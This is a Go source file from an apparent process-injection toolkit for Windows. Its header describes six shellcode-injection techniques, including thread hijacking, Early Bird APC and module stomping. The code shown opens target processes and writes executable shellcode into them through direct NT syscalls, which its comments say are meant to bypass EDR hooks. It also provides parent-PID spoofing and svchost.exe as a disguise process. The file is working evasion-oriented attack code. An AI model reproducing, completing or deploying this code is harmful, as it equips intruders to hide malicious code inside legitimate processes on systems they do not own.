//go:build windows

// Package injector implements shellcode injection into remote processes.
//
// Supported techniques:
//   CRT       — Classic Remote Thread: alloc+write+protect in target → NtCreateThreadEx
//   Hijack    — Thread Hijack: suspend thread → overwrite RIP → resume
//   APC       — APC Injection: queue APC to alertable thread
//   EarlyBird — Early Bird APC: create process suspended → inject before EP → resume
//   Stomp     — Module Stomp: overwrite loaded DLL .text section in remote process
//   Section   — Shared Section: NtCreateSection + NtMapViewOfSection in both processes
//
// All NT calls use direct syscalls via winsys.DoSyscall to bypass EDR hooks.
// Memory is never RWX: alloc RW → write → protect RX.
package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

// Technique selects the injection method.
type Technique int

const (
	TechCRT       Technique = iota // Classic Remote Thread
	TechHijack                     // Thread Hijack (suspend → overwrite RIP → resume)
	TechAPC                        // APC Injection (alertable thread)
	TechEarlyBird                  // Early Bird APC (new process, suspended)
	TechStomp                      // Module Stomp (overwrite remote .text section)
	TechSection                    // Shared Section (NtCreateSection + MapViewOfSection)
)

const (
	memCommitReserve = uintptr(0x3000)
	pageReadWrite    = uintptr(0x04)
	pageExecuteRead  = uintptr(0x20)
	processAllAccess = uintptr(0x1FFFFF)
)

var (
	modKernel32        = syscall.NewLazyDLL("kernel32.dll")
	procGetModHandle   = modKernel32.NewProc("GetModuleHandleW")
	procGetProcAddr    = modKernel32.NewProc("GetProcAddress")
	procLoadLibraryA   = modKernel32.NewProc("LoadLibraryA")
	procCreateProcessW = modKernel32.NewProc("CreateProcessW")
	procReadProcessMem = modKernel32.NewProc("ReadProcessMemory")
)

// Options controls injection behaviour.
type Options struct {
	// PID of target process (used by CRT, Hijack, APC, Stomp, Section).
	// Ignored by EarlyBird which spawns its own process.
	PID uint32

	// SacrificeProc is the path to the process spawned for EarlyBird injection.
	// Default: C:\Windows\System32\svchost.exe
	SacrificeProc string

	// SpoofParent, if true, uses PROC_THREAD_ATTRIBUTE_PARENT_PROCESS to spoof
	// the parent PID as explorer.exe.
	SpoofParent bool
}

// Inject executes shellcode into a target process using the chosen technique.
func Inject(sc []byte, tech Technique, opts Options) error {
	switch tech {
	case TechCRT:
		return injectCRT(sc, opts)
	case TechHijack:
		return injectHijack(sc, opts)
	case TechAPC:
		return injectAPC(sc, opts)
	case TechEarlyBird:
		return injectEarlyBird(sc, opts)
	case TechStomp:
		return injectStomp(sc, opts)
	case TechSection:
		return injectSection(sc, opts)
	default:
		return fmt.Errorf("unknown technique %d", tech)
	}
}

// openTarget opens a handle to PID with PROCESS_ALL_ACCESS using a direct
// NtOpenProcess syscall (bypasses OpenProcess hooks).
func openTarget(pid uint32) (uintptr, error) {
	type clientID struct {
		UniqueProcess uintptr
		UniqueThread  uintptr
	}
	type objectAttributes struct {
		Length    uint32
		_         [4]byte
		_         [6]uintptr
	}
	var oa objectAttributes
	oa.Length = uint32(unsafe.Sizeof(oa))
	cid := clientID{UniqueProcess: uintptr(pid)}

	var handle uintptr
	st := winsys.DoSyscall(winsys.SSNNtOpenProcess,
		uintptr(unsafe.Pointer(&handle)),
		processAllAccess,
		uintptr(unsafe.Pointer(&oa)),
		uintptr(unsafe.Pointer(&cid)),
		0, 0, 0, 0, 0, 0, 0)
	if st != 0 || handle == 0 {
		return 0, fmt.Errorf("NtOpenProcess(pid=%d): 0x%08x", pid, st)
	}
	return handle, nil
}

// allocWriteProtect allocates RW memory in hProc, writes sc, then makes it RX.
// Returns the remote address of the shellcode.
func allocWriteProtect(hProc uintptr, sc []byte) (uintptr, error) {
	var addr uintptr
	size := uintptr(len(sc))

	st := winsys.DoSyscall(winsys.SSNNtAllocateVirtualMemory,
		hProc,
		uintptr(unsafe.Pointer(&addr)),
		0,
		uintptr(unsafe.Pointer(&size)),
		memCommitReserve,
		pageReadWrite,
		0, 0, 0, 0, 0)
	if st != 0 || addr == 0 {
		return 0, fmt.Errorf("NtAllocateVirtualMemory: 0x%08x", st)
	}

	var written uintptr
	st = winsys.DoSyscall(winsys.SSNNtWriteVirtualMemory,
		hProc, addr,
		uintptr(unsafe.Pointer(&sc[0])),
		uintptr(len(sc)),
		uintptr(unsafe.Pointer(&written)),
		0, 0, 0, 0, 0, 0)
	if st != 0 {
		return 0, fmt.Errorf("NtWriteVirtualMemory: 0x%08x", st)
	}

	var old uint32
	base := addr
	st = winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		hProc,
		uintptr(unsafe.Pointer(&base)),
		uintptr(unsafe.Pointer(&size)),
		pageExecuteRead,
		uintptr(unsafe.Pointer(&old)),
		0, 0, 0, 0, 0, 0)
	if st != 0 {
		return 0, fmt.Errorf("NtProtectVirtualMemory RX: 0x%08x", st)
	}
	return addr, nil
}

// closeHandle closes an NT handle via direct syscall.
func closeHandle(h uintptr) {
	winsys.DoSyscall(winsys.SSNNtClose, h, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
}

// zero wipes a byte slice.
func zero(b []byte) {
	for i := range b {
		b[i] = 0
	}
}
